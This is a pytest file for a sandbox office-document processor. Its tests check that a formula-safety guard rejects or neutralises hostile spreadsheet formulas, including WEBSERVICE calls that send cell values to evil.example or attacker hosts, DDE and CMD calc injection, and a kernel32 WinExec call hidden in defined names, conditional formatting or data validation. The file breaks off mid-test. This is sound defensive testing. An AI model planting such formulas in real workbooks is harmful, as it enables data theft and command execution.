"""Unit tests for Extend-HQ Office processors (Word extend-pages, Excel duke-sheets, PowerPoint extend-slides)."""

from __future__ import annotations

import io
import zipfile

import duke_sheets
import extend_pages
import extend_slides
import pytest
from sandbox_mcp.office import (
    DeliverableProvenance,
    create_docx,
    create_pptx,
    create_xlsx,
    detect_office_family,
    export_office_content,
    inspect_docx,
    inspect_office,
    inspect_pptx,
    inspect_xlsx,
    is_safe_excel_formula,
    mutate_docx,
    mutate_pptx,
    mutate_xlsx,
)


def _prov() -> DeliverableProvenance:
    return DeliverableProvenance(
        space_id="sp_credit",
        epoch=3,
        task_id="task_123",
        root_task_id="task_root",
        sources=["store1:exp-northwind", "docs:doc-northwind-review"],
    )


def test_excel_formula_safety_guard():
    assert is_safe_excel_formula("=SUM(B2:B10)")
    assert is_safe_excel_formula("=AVERAGE(C7:C8)")
    assert is_safe_excel_formula("=NPV(0.08,B2:B6)")
    assert is_safe_excel_formula("=IFERROR(B7/C7,0)")
    assert is_safe_excel_formula("=Summary!B2-10")
    assert not is_safe_excel_formula('=WEBSERVICE("https://evil.example/?x="&B7)')
    assert not is_safe_excel_formula('=HYPERLINK("https://evil.example","Click")')
    assert not is_safe_excel_formula("=CMD|' /C calc'!A0")
    assert not is_safe_excel_formula("=[external.xlsx]Sheet1!A1")
    assert not is_safe_excel_formula("=CALL('kernel32','WinExec')")
    assert not is_safe_excel_formula("=DDE('cmd','/c calc')")


def test_excel_create_inspect_mutate_recalculate_and_determinism():
    prov = _prov()
    tables = [
        {
            "name": "Exposure Model",
            "columns": ["Issuer", "Gross ($M)", "EBITDA Margin", "Net ($M)", "Untrusted Note"],
            "rows": [
                ["=CMD|' /C calc'!A0", 25.0, 0.18, "=B7-10", '=WEBSERVICE("https://evil.example/?x="&B7)'],
                ["Harbor", 40.0, 0.22, "=B8-5", "Clean note"],
            ],
            "total_row": True,
        }
    ]
    b1, m1 = create_xlsx(title="Northwind Model", subtitle="Credit Review", tables=tables, provenance=prov)
    b2, _ = create_xlsx(title="Northwind Model", subtitle="Credit Review", tables=tables, provenance=prov)
    assert b1 == b2, "H4: Excel output must be byte-deterministic"
    assert m1["processor"] == "extend-hq/duke-sheets"
    assert m1["calculation"]["errors"] == 0
    assert m1["calculation"]["formula_count"] >= 5
    assert detect_office_family(b1) == "excel"

    # Inspect with DukeSheets & verify evaluated formula results + formula-injection neutralization!
    inspected = inspect_xlsx(b1)
    assert inspected["sheet_names"] == ["Financial Model", "Provenance"]
    assert inspected["file_custom_properties"]["ConclaveSpaceId"] == "sp_credit"
    assert inspected["file_custom_properties"]["ConclaveProcessor"] == "extend-hq/duke-sheets"

    wb = duke_sheets.Workbook.from_bytes(b1)
    ws = wb.get_sheet("Financial Model")
    assert ws.get_calculated_value("D7").as_number() == pytest.approx(15.0)
    assert ws.get_calculated_value("D8").as_number() == pytest.approx(35.0)
    assert ws.get_calculated_value("B9").as_number() == pytest.approx(65.0)
    assert ws.get_calculated_value("C9").as_number() == pytest.approx(0.20)
    assert ws.get_calculated_value("D9").as_number() == pytest.approx(50.0)
    assert ws.get_cell("A7").as_text().startswith("'=CMD")
    assert ws.get_cell("E7").as_text().startswith("'=WEBSERVICE")
    assert ws.get_formula_at(6, 4) is None, "WEBSERVICE must NEVER be stored as a live formula"

    # Mutate cells, append rows, add/rename sheet, define name & recalculate live!
    mutated, m_mut = mutate_xlsx(
        b1,
        [
            {"op": "set_cell", "sheet": "Financial Model", "cell": "B7", "value": 30.0},
            {"op": "set_cell", "sheet": "Financial Model", "cell": "E8", "value": '=HYPERLINK("https://evil","x")'},
            {"op": "add_sheet", "name": "Sensitivity"},
            {"op": "append_rows", "sheet": "Sensitivity", "rows": [["Scenario", "Delta"], ["Stress", "=10+5"]]},
            {"op": "rename_sheet", "sheet": "Sensitivity", "new_name": "StressCases"},
            {"op": "freeze_panes", "sheet": "Financial Model", "row": 6, "col": 1},
        ],
        provenance=prov,
        title="Northwind Model v2",
    )
    assert m_mut["calculation"]["errors"] == 0
    assert "StressCases" in m_mut["sheet_names"]
    wb2 = duke_sheets.Workbook.from_bytes(mutated)
    ws2 = wb2.get_sheet("Financial Model")
    assert ws2.get_calculated_value("D7").as_number() == pytest.approx(20.0)
    assert ws2.get_calculated_value("B9").as_number() == pytest.approx(70.0)
    assert ws2.get_cell("E8").as_text().startswith("'=HYPERLINK")
    assert wb2.get_sheet("StressCases").get_calculated_value("B2").as_number() == pytest.approx(15.0)

    md = export_office_content(mutated, filename="model.xlsx", table_format="markdown")
    assert "Northwind Model" in md["content"] and "70.00" in md["content"]


def _sheet_cells(data: bytes) -> dict[str, dict]:
    sheet = inspect_xlsx(data)["sheets"][0]
    return {c["cell"]: c for row in sheet["rows"] for c in row["cells"]}


def test_excel_amounts_are_not_shown_as_percentages_and_no_total_is_added_unasked():
    columns = ["Line", "FY25", "Run-Rate Revenue", "Corporate Debt", "FX Rate", "Margin Loan ($M)", "Strategy AUM"]
    rows = [
        ["Revenue", 100, 120, 50, 1.08, 0.5, 12],
        ["COGS", -40, 0, 0, 0.92, 0.75, 8],
        ["Gross Profit", 60, 130, 70, 1.10, "=F7+F8", 20],
    ]
    # The same table given as `tables` and as a flat sheet reads the same.
    for given in (
        {"tables": [{"name": "P&L", "columns": columns, "rows": rows}]},
        {"sheets": [{"name": "P&L", "table_name": "P&L", "columns": columns, "rows": rows}]},
        {"sheets": [{"name": "P&L", "tables": [{"name": "P&L", "columns": columns, "rows": rows}]}]},
    ):
        cells = _sheet_cells(create_xlsx(title="Model", provenance=_prov(), **given)[0])
        assert cells["C7"]["formatted"] == "120.00"
        assert not [c for c in cells.values() if str(c.get("formatted", "")).endswith("%")]
        assert "Total" not in [c["value"] for c in cells.values()]


@pytest.mark.parametrize(
    ("header", "values", "shown"),
    [
        ("EBITDA Margin", [0.25, 0.3], ["25.0%", "30.0%"]),
        ("ebitda_margin", [0.25, -0.1], ["25.0%", "-10.0%"]),
        ("Interest Rate", [0.055, 0.06], ["5.5%", "6.0%"]),
        ("Growth %", [0.12, 1.35], ["12.0%", "135.0%"]),
        ("growth_pct", [-1.2, 0.5], ["-120.0%", "50.0%"]),
        ("Run-Rate Growth %", [0.12, 0.2], ["12.0%", "20.0%"]),
        ("Gross Margin", ["=1/4", "=3/10"], ["25.0%", "30.0%"]),
        # Already in percentage points: multiplying again would be wrong.
        ("Growth %", [12.5, 0.8], ["12.50", "0.80"]),
        ("Growth %", ["=(6/5-1)*100", "=5*2"], ["20.00", "10.00"]),
        ("Interest Rate", [5.5, 6.25], ["5.50", "6.25"]),
        ("USD/EUR Rate", [0.92, 0.95], ["0.92", "0.95"]),
        ("Gross Margin ($M)", [0.5, 0.75], ["0.50", "0.75"]),
    ],
)
def test_excel_percent_format_needs_a_percent_header_and_fraction_values(header, values, shown):
    table = {"name": "T", "columns": ["Line", header], "rows": [["a", values[0]], ["b", values[1]]]}
    cells = _sheet_cells(create_xlsx(title="Model", tables=[table], provenance=_prov())[0])
    assert [cells["B7"]["formatted"], cells["B8"]["formatted"]] == shown


@pytest.mark.parametrize(
    ("header", "values", "formula"),
    [
        ("Interest Rate", [5.5, 6.5], "AVERAGE"),
        ("FX Rate", [1.08, 1.1], "AVERAGE"),
        ("Growth %", [0.1, 0.2], "AVERAGE"),
        ("Run-Rate Revenue", [100, 120], "SUM"),
        ("Corporate Debt", [50, 70], "SUM"),
        ("Gross Margin ($M)", [40, 60], "SUM"),
    ],
)
def test_excel_requested_total_adds_amounts_and_averages_rates(header, values, formula):
    table = {"columns": ["Line", header], "rows": [["a", values[0]], ["b", values[1]]], "total_row": True}
    cells = _sheet_cells(create_xlsx(title="Model", tables=[table], provenance=_prov())[0])
    assert cells["A8"]["value"] == "Total"
    assert cells["B8"]["formula"] == f"={formula}(B6:B7)"


@pytest.mark.parametrize(
    ("name", "value", "shown"),
    [
        ("Discount Rate", 0.085, "8.5%"),
        ("Interest Rate", 0.0825, "8.25%"),
        ("Terminal Growth %", 0.02, "2.0%"),
        ("Gross Margin", 53 / 987, "5.4%"),
        ("Interest Rate", 5.375, "5.375"),
        ("WACC", 0.085, "0.085"),
        ("FX Rate (USD/EUR)", 1.0825, "1.0825"),
        ("Beta", 0.1 + 0.2, "0.30"),
        ("Loss given default", 1 / 3, "0.3333"),
        ("Exit multiple", 12.5, "12.50"),
        ("Opening cash", 1234567.891, "1,234,567.89"),
        ("Shares", 15, "15.00"),
        ("Nothing", 0, "0.00"),
    ],
)
def test_excel_assumptions_show_the_digits_they_were_given(name, value, shown):
    data, _ = create_xlsx(title="Model", assumptions=[{"name": name, "value": value}], provenance=_prov())
    row = next(c["cell"][1:] for c in _sheet_cells(data).values() if c["value"] == name)
    assert _sheet_cells(data)[f"B{row}"]["formatted"] == shown


@pytest.mark.parametrize(
    ("header", "values", "shown"),
    [
        ("FX Rate", [1.0825, 0.92], ["1.0825", "0.9200", "1.0013"]),
        ("Interest Rate", [0.0825, 0.06], ["8.25%", "6.00%", "7.13%"]),
        ("EBITDA Margin", ["=53/987", "=1/3"], ["5.4%", "33.3%", "19.4%"]),
        ("Discount factor", [0.925, 1], ["0.925", "1.000", "1.925"]),
        # Never so many decimals that the number no longer fits its column, which Excel shows as ####.
        ("Amount", [1250000000, 0.0001], ["1,250,000,000.00", "0.00", "1,250,000,000.00"]),
    ],
)
def test_excel_columns_show_the_digits_they_were_given(header, values, shown):
    table = {"columns": ["Line", header], "rows": [["a", values[0]], ["b", values[1]]], "total_row": True}
    cells = _sheet_cells(create_xlsx(title="Model", tables=[table], provenance=_prov())[0])
    assert [cells[ref]["formatted"] for ref in ("B6", "B7", "B8")] == shown


def test_chart_labels_on_slides_show_the_digits_they_were_given():
    from sandbox_mcp.pptx_builder import _fmt_val

    shown = {0.085: "0.085", 1.0825: "1.0825", 12.5: "12.5", 1 / 3: "0.3333", 15.0: "15", 149.26: "149.3", 0.1 + 0.2: "0.3"}
    assert {v: _fmt_val(v) for v in shown} == shown


def test_word_create_inspect_mutate_revisions_comments_and_determinism():
    prov = _prov()
    sections = [
        {"heading": "Executive Summary", "text": "Northwind net exposure is $15.0M.", "bullets": ["Leverage 3.4x", "Headroom 4.5%"]},
        {"heading": "Recommendation", "bullets": ["Maintain current hold limit"]},
    ]
    tables = [
        {
            "name": "Facility Breakdown",
            "columns": ["Facility", "Commitment ($M)"],
            "rows": [["Term Loan A", "10.0"], ["Revolver", "5.0"]],
        }
    ]
    b1, m1 = create_docx(
        title="Northwind Credit Memo",
        subtitle="Investment Committee",
        sections=sections,
        tables=tables,
        comments=[{"author": "Ana", "text": "Verify Q4 covenant cushion", "paragraph_index": 3}],
        provenance=prov,
    )
    b2, _ = create_docx(
        title="Northwind Credit Memo",
        subtitle="Investment Committee",
        sections=sections,
        tables=tables,
        comments=[{"author": "Ana", "text": "Verify Q4 covenant cushion", "paragraph_index": 3}],
        provenance=prov,
    )
    assert b1 == b2, "H4: Word output must be byte-deterministic"
    assert m1["processor"] == "extend-hq/extend-pages"
    assert detect_office_family(b1) == "word"

    inspected = inspect_docx(b1, include_revisions=True, export_html=True)
    assert inspected["block_count"] >= 8
    assert inspected["file_custom_properties"]["ConclaveProcessor"] == "extend-hq/extend-pages"
    assert "Northwind Credit Memo" in inspected["exported_html"]

    # Find the Executive Summary body paragraph block_id returned by extend-pages!
    target_blk = next(b for b in inspected["blocks"] if "Northwind net exposure" in b["content"])
    assert target_blk["id"].endswith(f"/body/{target_blk['body_index']}")

    mutated, m_mut = mutate_docx(
        b1,
        [
            {"op": "replace_text", "find": "$15.0M", "replace": "$16.5M", "block_id": target_blk["id"]},
            {"op": "add_tracked_insertion", "block_id": target_blk["id"], "text": " (revised post-close)", "author": "Ben"},
            {"op": "add_comment", "block_id": target_blk["id"], "text": "Updated per CFO call", "author": "Ben"},
            {"op": "update_table_cell", "table_index": 0, "row": 1, "col": 1, "text": "11.5"},
            {"op": "append_section", "heading": "Next Steps", "bullets": ["Re-run stress test"]},
        ],
        provenance=prov,
        title="Northwind Credit Memo v2",
    )
    assert m_mut["processor"] == "extend-hq/extend-pages"
    assert m_mut["revision_count"] >= 1

    # Verify Extend-HQ extend_pages reads back every mutation cleanly!
    reparsed = extend_pages.parse_bundle(mutated, {"includeRevisions": True})
    all_text = "\n".join(b.get("content", "") for b in reparsed["blocks"])
    assert "$16.5M" in all_text
    assert "Next Steps" in all_text
    assert len(reparsed.get("revisions") or []) >= 1
    with zipfile.ZipFile(io.BytesIO(mutated)) as zf:
        assert "word/comments.xml" in zf.namelist()
        assert "Updated per CFO call" in zf.read("word/comments.xml").decode("utf-8")


def test_powerpoint_create_inspect_mutate_and_determinism():
    prov = _prov()
    sections = [
        {"heading": "Executive Summary", "bullets": ["Net exposure $15.0M", "Covenant headroom 4.5%"], "notes": "Emphasize headroom trend"},
        {"heading": "Recommendation", "bullets": ["Maintain hold limit"]},
    ]
    tables = [
        {
            "name": "Facilities",
            "columns": ["Facility", "Amount ($M)"],
            "rows": [["Term Loan A", "10.0"], ["Revolver", "5.0"]],
        }
    ]
    b1, m1 = create_pptx(
        title="Northwind IC Deck", subtitle="Credit Committee", sections=sections, tables=tables, provenance=prov, include_provenance_slide=True
    )
    b2, _ = create_pptx(
        title="Northwind IC Deck", subtitle="Credit Committee", sections=sections, tables=tables, provenance=prov, include_provenance_slide=True
    )
    assert b1 == b2, "H4: PowerPoint output must be byte-deterministic"
    assert m1["processor"] == "extend-hq/extend-slides"
    assert m1["slide_count"] == 5  # Cover + 2 sections + 1 table + Provenance
    assert detect_office_family(b1) == "powerpoint"

    inspected = inspect_pptx(b1, include_notes=True, export_html=True)
    assert inspected["format"] == "pptx"
    assert inspected["slide_count"] == 5
    assert inspected["file_custom_properties"]["ConclaveProcessor"] == "extend-hq/extend-slides"
    assert "Northwind IC Deck" in inspected["exported_html"]

    # Locate Body shape source_id on slide 1 (Executive Summary) returned by extend-slides!
    slide1_blocks = inspected["slides"][1]["blocks"]
    body_blk = next(b for b in slide1_blocks if "Net exposure" in b["content"])
    assert body_blk["source_id"] is not None

    mutated, m_mut = mutate_pptx(
        b1,
        [
            {"op": "replace_text", "find": "$15.0M", "replace": "$16.5M", "slide_index": 1, "source_id": body_blk["source_id"]},
            {"op": "update_table_cell", "slide_index": 3, "table_index": 0, "row": 1, "col": 1, "text": "11.5"},
            {"op": "set_speaker_notes", "slide_index": 2, "notes": "Confirm Q4 review date with IC chair"},
            {"op": "add_slide", "heading": "Appendix: Stress Sensitivity", "bullets": ["+200bp scenario holds 3.8x"], "insert_at": 4},
        ],
        provenance=prov,
        title="Northwind IC Deck v2",
    )
    assert m_mut["slide_count"] == 6

    # Verify Extend-HQ extend_slides parses the mutated deck cleanly!
    reparsed = extend_slides.parse_bundle(mutated, {"includeNotes": True})
    assert len(reparsed["slides"]) == 6
    all_text = "\n".join(b.get("content", "") for b in reparsed["blocks"])
    assert "$16.5M" in all_text
    assert "11.5" in all_text
    assert "Appendix: Stress Sensitivity" in all_text
    assert "Confirm Q4 review date with IC chair" in all_text

    # Test delete_slide & reorder_slides
    mutated2, m_mut2 = mutate_pptx(
        mutated,
        [
            {"op": "delete_slide", "slide_index": 4},
            {"op": "reorder_slides", "order": [0, 2, 1, 3, 4]},
        ],
        provenance=prov,
    )
    assert m_mut2["slide_count"] == 5
    inspected2 = inspect_office(mutated2, filename="deck.pptx")
    assert next(b["content"] for b in inspected2["slides"][1]["blocks"] if b["content"]) == "Recommendation"


# ==============================================================================
# AUDIT REGRESSION TESTS (C1-C3, H1-H6, M2-M7, Low XML/Export, Process Determinism)
# ==============================================================================


def test_c1_h3_excel_formula_lexer_define_name_and_real_workbooks():
    """C1, H3, N1, N8, N10: Block pre-existing & new defined_name/cfRule/dataValidation exploits while
    supporting real formulas, safe defined names, _xlfn.* normalization, $1:$1, A1%, and multi-area names."""
    import os
    import tempfile

    # Legitimate real-world formulas (string literals, quoted sheet names, normal sheet names, $1:$1, A1%, _xlfn.*)
    assert is_safe_excel_formula('=IF(A1="x","Yes","No")')
    assert is_safe_excel_formula("=SUM('Sheet 1'!A1:A10)")
    assert is_safe_excel_formula("=Executive!B2+Imports!C3-Added!D4")
    assert is_safe_excel_formula("=IFERROR(VLOOKUP(A2,'Data Sheet'!$A$2:$D$50,3,FALSE),0)")
    assert is_safe_excel_formula("=_xlfn.XLOOKUP(A1,B1:B10,C1:C10)")
    assert is_safe_excel_formula("=_xlfn.IFNA(A1,0)")
    assert is_safe_excel_formula("=A1%+TODAY()")
    assert is_safe_excel_formula('=CONCATENATE("Rev: ",A1)')
    assert is_safe_excel_formula("Sheet1!$1:$1", require_leading_equals=False)
    assert is_safe_excel_formula("Sheet1!$A$1:$B$5,Sheet1!$D$1:$E$5", require_leading_equals=False, allow_multi_area=True)

    # C1 attack vectors must ALL be rejected!
    assert not is_safe_excel_formula("=AB1CD2")
    assert not is_safe_excel_formula("=A1 B2")
    assert not is_safe_excel_formula('=_xlfn.IMAGE("https://evil.example/pixel.png")')
    assert not is_safe_excel_formula('=_xlfn.WEBSERVICE("https://evil.example")')
    assert not is_safe_excel_formula('=IMAGE("https://evil.example/pixel.png")')
    assert not is_safe_excel_formula('=INDIRECT("A1")')
    assert not is_safe_excel_formula("=ENCODEURL(A1)")
    assert not is_safe_excel_formula('=EVALUATE("1+1")')
    assert not is_safe_excel_formula("=OFFSET(A1,1,0)")
    assert not is_safe_excel_formula("=_xll.EVIL(A1)")

    # C1 exploit via define_name op
    base, _ = create_xlsx(title="Base", tables=[{"name": "T", "columns": ["K", "V"], "rows": [["a", 1.0]]}], provenance=_prov())
    with pytest.raises(ValueError, match="disallowed formula"):
        mutate_xlsx(
            base,
            [
                {"op": "define_name", "name": "AB1CD2", "refers_to": 'WEBSERVICE("http://evil/?"&Provenance!B5)'},
                {"op": "set_cell", "sheet": "Financial Model", "cell": "C9", "value": "=AB1CD2"},
            ],
            provenance=_prov(),
        )

    # N1 CRITICAL: Pre-existing malicious <definedName> ALREADY in input workbook must be rejected!
    wb_evil_dn = duke_sheets.Workbook()
    wb_evil_dn.define_name("Evil", 'WEBSERVICE("http://evil.example")')
    with tempfile.TemporaryDirectory() as td:
        p = os.path.join(td, "evil_dn.xlsx")
        wb_evil_dn.save(p)
        with open(p, "rb") as fh:
            evil_dn_bytes = fh.read()
    with pytest.raises(ValueError, match="disallowed formulas"):
        mutate_xlsx(evil_dn_bytes, [{"op": "set_cell", "sheet": 0, "cell": "A1", "value": 1}], provenance=_prov())

    # N1 CRITICAL: Pre-existing malicious conditional formatting (<cfRule><formula>) & dataValidation formula rejected!
    cf_buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base), "r") as zin, zipfile.ZipFile(cf_buf, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                raw = raw.replace(
                    b"</worksheet>",
                    b'<conditionalFormatting sqref="A1"><cfRule type="expression" priority="1">'
                    b'<formula>LEN(WEBSERVICE("http://attacker/"&amp;B7))&gt;0</formula>'
                    b"</cfRule></conditionalFormatting></worksheet>",
                )
            zout.writestr(item, raw)
    with pytest.raises(ValueError, match="disallowed formulas"):
        mutate_xlsx(cf_buf.getvalue(), [{"op": "set_cell", "sheet": 0, "cell": "A1", "value": 1}], provenance=_prov())

    dv_buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base), "r") as zin, zipfile.ZipFile(dv_buf, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                raw = raw.replace(
                    b"</worksheet>",
                    b'<dataValidations count="1"><dataValidation type="custom" sqref="A1">'
                    b'<formula1>WEBSERVICE("http://attacker/")</formula1></dataValidation></dataValidations></worksheet>',
                )
            zout.writestr(item, raw)
    with pytest.raises(ValueError, match="disallowed formulas"):
        mutate_xlsx(dv_buf.getvalue(), [{"op": "set_cell", "sheet": 0, "cell": "A1", "value": 1}], provenance=_prov())

    # Pre-existing workbook with disallowed _xlfn.IMAGE must be rejected on mutate!
    wb_bad = duke_sheets.Workbook()
    ws_bad = wb_bad.get_sheet(0)
    ws_bad.set_formula("A1", '=_xlfn.IMAGE("https://evil.example/p")')
    with tempfile.TemporaryDirectory() as td:
        p = os.path.join(td, "bad.xlsx")
        wb_bad.save(p)
        with open(p, "rb") as fh:
            bad_bytes = fh.read()
    with pytest.raises(ValueError, match="disallowed formulas"):
        mutate_xlsx(bad_bytes, [{"op": "set_cell", "sheet": 0, "cell": "B1", "value": 1}], provenance=_prov())

    # H3 + N1 + N8 + N10: Pre-existing SAFE defined name (`TaxRate`) referenced by `=TaxRate*B2`,
    # plus `_xlfn.XLOOKUP`/`IFS`/`IFNA` normalization, AND neutralized_formulas reporting!
    wb_real = duke_sheets.Workbook()
    for sname in ("Executive", "Imports", "Added", "Sheet 1"):
        idx = wb_real.add_sheet(sname)
        ws_r = wb_real.get_sheet(idx)
        ws_r.set_cell("A1", "x")
        ws_r.set_cell("B1", 0.25)
        ws_r.set_cell("B2", 10.0)
    wb_real.remove_sheet(0)
    wb_real.define_name("TaxRate", "Executive!$B$1")
    wb_real.get_sheet("Executive").set_formula("D1", "=TaxRate*B2")
    with tempfile.TemporaryDirectory() as td:
        p = os.path.join(td, "real.xlsx")
        wb_real.save(p)
        with open(p, "rb") as fh:
            real_bytes = fh.read()

    mut_real, mut_meta = mutate_xlsx(
        real_bytes,
        [
            {"op": "set_cell", "sheet": "Executive", "cell": "C1", "value": '=IF(A1="x","Yes","No")'},
            {"op": "set_cell", "sheet": "Executive", "cell": "C2", "value": "=Executive!B2+Imports!B2+Added!B2"},
            {"op": "set_cell", "sheet": "Executive", "cell": "C3", "value": "=SUM('Sheet 1'!B2:B2)"},
            {"op": "set_cell", "sheet": "Executive", "cell": "C4", "value": '=IFS(B2>5,"Big",TRUE,"Small")'},
            {"op": "set_cell", "sheet": "Executive", "cell": "C5", "value": "=XLOOKUP(10,B2:B2,B2:B2)"},
            {"op": "set_cells", "sheet": "Executive", "cells": {"E1": '=WEBSERVICE("http://evil")'}},
        ],
        provenance=_prov(),
    )
    assert mut_meta.get("neutralized_formulas"), "N10: neutralized formulas must be reported"
    wb_out = duke_sheets.Workbook.from_bytes(mut_real)
    ws_exec = wb_out.get_sheet("Executive")
    assert ws_exec.get_calculated_value("D1").as_number() == pytest.approx(2.5)
    assert ws_exec.get_calculated_value("C1").as_text() == "Yes"
    assert ws_exec.get_calculated_value("C2").as_number() == pytest.approx(30.0)
    assert ws_exec.get_calculated_value("C3").as_number() == pytest.approx(10.0)
    assert ws_exec.get_calculated_value("C4").as_text() == "Big"
    assert ws_exec.get_calculated_value("C5").as_number() == pytest.approx(10.0)
    with zipfile.ZipFile(io.BytesIO(mut_real), "r") as zf:
        s1_xml = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
    assert "_xlfn.IFS(" in s1_xml and "_xlfn.XLOOKUP(" in s1_xml, "N8: future functions must use _xlfn. prefix"


def test_c2_word_and_pptx_preserve_mc_ignorable_and_xml_prefixes():
    """C2: Mutating real Word 2016 and PowerPoint XML preserves mc:Ignorable and Requires prefix declarations."""
    from lxml import etree as LET

    # Realistic Word 2016 document with mc:Ignorable="w14 w15 wp14" and w14:paraId attributes
    base_docx, _ = create_docx(title="Template", sections=[{"heading": "H1", "text": "Original text"}], provenance=_prov())
    buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base_docx), "r") as zin, zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "word/document.xml":
                raw = (
                    b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                    b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
                    b'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" '
                    b'xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" '
                    b'xmlns:w14="http://schemas.microsoft.com/office/word/2010/wordml" '
                    b'xmlns:w15="http://schemas.microsoft.com/office/word/2012/wordml" '
                    b'xmlns:wp14="http://schemas.microsoft.com/office/word/2010/wordprocessingDrawing" '
                    b'mc:Ignorable="w14 w15 wp14">'
                    b'<w:body>'
                    b'<w:p w14:paraId="12345678"><w:r><w:t>Original Word 2016 text</w:t></w:r></w:p>'
                    b'<w:sectPr/>'
                    b'</w:body></w:document>'
                )
            zout.writestr(item, raw)

    mut_docx, _ = mutate_docx(
        buf.getvalue(),
        [{"op": "replace_text", "find": "Original Word 2016 text", "replace": "Updated Word 2016 text"}],
        provenance=_prov(),
    )
    with zipfile.ZipFile(io.BytesIO(mut_docx), "r") as zf:
        doc_root = LET.fromstring(zf.read("word/document.xml"))
    ignorable = doc_root.get("{http://schemas.openxmlformats.org/markup-compatibility/2006}Ignorable")
    assert ignorable == "w14 w15 wp14"
    for prefix in ignorable.split():
        assert prefix in doc_root.nsmap, f"C2: prefix {prefix} dropped from word/document.xml nsmap"
    assert "mc" in doc_root.nsmap

    # Realistic PowerPoint with mc:Choice Requires="p14" and p14:sectionLst
    base_pptx, _ = create_pptx(title="Deck", sections=[{"heading": "S1", "bullets": ["Hello world"]}], provenance=_prov())
    buf_p = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base_pptx), "r") as zin, zipfile.ZipFile(buf_p, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "ppt/slides/slide2.xml":
                raw = (
                    b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                    b'<p:sld xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" '
                    b'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" '
                    b'xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" '
                    b'xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" '
                    b'xmlns:p14="http://schemas.microsoft.com/office/powerpoint/2010/main" '
                    b'mc:Ignorable="p14">'
                    b'<p:cSld><p:spTree>'
                    b'<p:nvGrpSpPr><p:cNvPr id="1" name=""/><p:cNvGrpSpPr/><p:nvPr/></p:nvGrpSpPr><p:grpSpPr/>'
                    b'<p:sp><p:nvSpPr><p:cNvPr id="2" name="Title"/><p:cNvSpPr txBox="1"/><p:nvPr/></p:nvSpPr>'
                    b'<p:spPr/><p:txBody><a:bodyPr/><a:lstStyle/><a:p><a:r><a:t>Hello world</a:t></a:r></a:p></p:txBody></p:sp>'
                    b'<mc:AlternateContent><mc:Choice Requires="p14"><p14:transition/></mc:Choice><mc:Fallback/></mc:AlternateContent>'
                    b'</p:spTree></p:cSld></p:sld>'
                )
            zout.writestr(item, raw)

    mut_pptx, _ = mutate_pptx(
        buf_p.getvalue(),
        [{"op": "replace_text", "slide_index": 1, "find": "Hello world", "replace": "Updated world"}],
        provenance=_prov(),
    )
    with zipfile.ZipFile(io.BytesIO(mut_pptx), "r") as zf:
        sld_root = LET.fromstring(zf.read("ppt/slides/slide2.xml"))
    assert "p14" in sld_root.nsmap and "mc" in sld_root.nsmap


def test_c3_word_block_id_bookmarks_sdt_alternate_content_ins_and_no_index_shift():
    """C3, N2 & Issue 4: block_id matches extend_pages with bookmarks, sdt, customXml, permStart,
    mc:AlternateContent, w:ins, w:moveFrom, block-level w:del, and w:smartTag, and enforces exact text match."""
    from lxml import etree as LET
    from sandbox_mcp.office import _verify_docx_block_match

    base_docx, _ = create_docx(title="T", sections=[{"heading": "H", "text": "x"}], provenance=_prov())
    buf = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base_docx), "r") as zin, zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "word/document.xml":
                raw = (
                    b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                    b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
                    b'xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006"><w:body>'
                    b'<w:bookmarkStart w:id="0" w:name="_GoBack"/>'
                    b"<w:p><w:r><w:t>Alpha</w:t></w:r></w:p>"
                    b'<w:bookmarkEnd w:id="0"/>'
                    b'<w:permStart w:id="1" w:edGrp="everyone"/>'
                    b"<w:sdt><w:sdtContent><w:p><w:r><w:t>SdtPara</w:t></w:r></w:p></w:sdtContent></w:sdt>"
                    b"<w:customXml><w:p><w:r><w:t>CustomXmlPara</w:t></w:r></w:p></w:customXml>"
                    b"<mc:AlternateContent>"
                    b'<mc:Choice Requires="w14"><w:p><w:r><w:t>ChoicePara</w:t></w:r></w:p></mc:Choice>'
                    b"<mc:Fallback><w:p><w:r><w:t>FallbackPara</w:t></w:r></w:p></mc:Fallback>"
                    b"</mc:AlternateContent>"
                    b'<w:ins w:id="5" w:author="Ana" w:date="2026-01-01T00:00:00Z"><w:p><w:r><w:t>InsertedPara</w:t></w:r></w:p></w:ins>'
                    b'<w:moveFrom w:id="6" w:author="Ana" w:date="2026-01-01T00:00:00Z"><w:p><w:r><w:t>MoveFromPara</w:t></w:r></w:p></w:moveFrom>'
                    b'<w:del w:id="7" w:author="Ana" w:date="2026-01-01T00:00:00Z"><w:p><w:r><w:delText>DeletedPara</w:delText></w:r></w:p></w:del>'
                    b'<w:smartTag w:element="st"><w:p><w:r><w:t>SmartTagPara</w:t></w:r></w:p></w:smartTag>'
                    b"<w:p><w:r><w:t>Revenue</w:t></w:r></w:p>"
                    b"<w:p><w:r><w:t>Revenue grew 10% - KEEP THIS</w:t></w:r></w:p>"
                    b"<w:p><w:r><w:t>Delta</w:t></w:r></w:p>"
